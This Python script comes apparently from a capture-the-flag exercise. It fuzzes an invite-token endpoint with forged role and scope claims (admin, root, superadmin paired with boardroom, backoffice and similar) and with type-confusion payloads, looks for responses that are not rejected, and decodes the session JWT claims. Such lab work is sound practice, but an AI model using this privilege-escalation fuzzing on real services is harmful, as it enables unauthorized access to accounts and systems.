import sys,time,json,base64
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from invite_client import make_invite, post
now=int(time.time()); E="agent72@example.com"
roles=["admin","executive","director","chair","chairman","board","decider","decision-maker","staff","operator","backoffice","superadmin","owner","root","internal"]
scopes=["backoffice","decisions","room","boardroom","warroom","situation-room","control-room","panel","console","full","all","*","admin","executive","board"]
pairs=[("admin","boardroom"),("admin","situation-room"),("admin","control-room"),("admin","warroom"),("admin","backoffice-v2"),
       ("executive","decisions"),("executive","room"),("decider","decisions"),("decider","room"),("chair","boardroom"),("board","decisions"),("director","boardroom"),("staff","room"),("operator","room"),("internal","room"),("root","room"),("owner","room"),("superadmin","backoffice")]
extra_payloads=[
 ("scope-list", {"email":E,"role":"admin","scope":["backoffice","decisions"],"exp":now+3600}),
 ("scope-list2", {"email":E,"role":"admin","scope":["decisions","backoffice"],"exp":now+3600}),
 ("scope-dict", {"email":E,"role":"admin","scope":{"name":"backoffice","grant":"decisions"},"exp":now+3600}),
 ("role-list", {"email":E,"role":["admin"],"scope":"backoffice","exp":now+3600}),
 ("role-dict", {"email":E,"role":{"name":"admin"},"scope":"backoffice","exp":now+3600}),
 ("extra-perm", {"email":E,"role":"admin","scope":"backoffice","exp":now+3600,"perms":["room","decisions"],"grant":"room"}),
 ("scope-array-room", {"email":E,"role":"admin","scope":"room","exp":now+3600,"roles":["admin"],"admin":True}),
]
pairs=[p for p in pairs if p[1] in scopes]
print("pairs",len(pairs),"extras",len(extra_payloads),flush=True)
for r,s in pairs:
    p={"email":E,"role":r,"scope":s,"exp":now+3600}
    st,h,body=post(make_invite(p))
    if st!=403:
        print("PAIR ACCEPTED",r,s,st,body[:150],flush=True)
    else:
        print("rej",r,s,flush=True)
    time.sleep(0.5)
for name,p in extra_payloads:
    st,h,body=post(make_invite(p))
    sc=h.get("Set-Cookie","")
    tok=sc.split("ct_session=")[1].split(";")[0] if "ct_session=" in sc else ""
    claims=None
    if tok:
        t=tok.split("."); claims=json.loads(base64.urlsafe_b64decode(t[1]+'='*(-len(t[1])%4)))
    print("EXTRA",name,st,body[:120],"claims" if claims else "",claims,flush=True)
    time.sleep(0.5)
print("DONE")
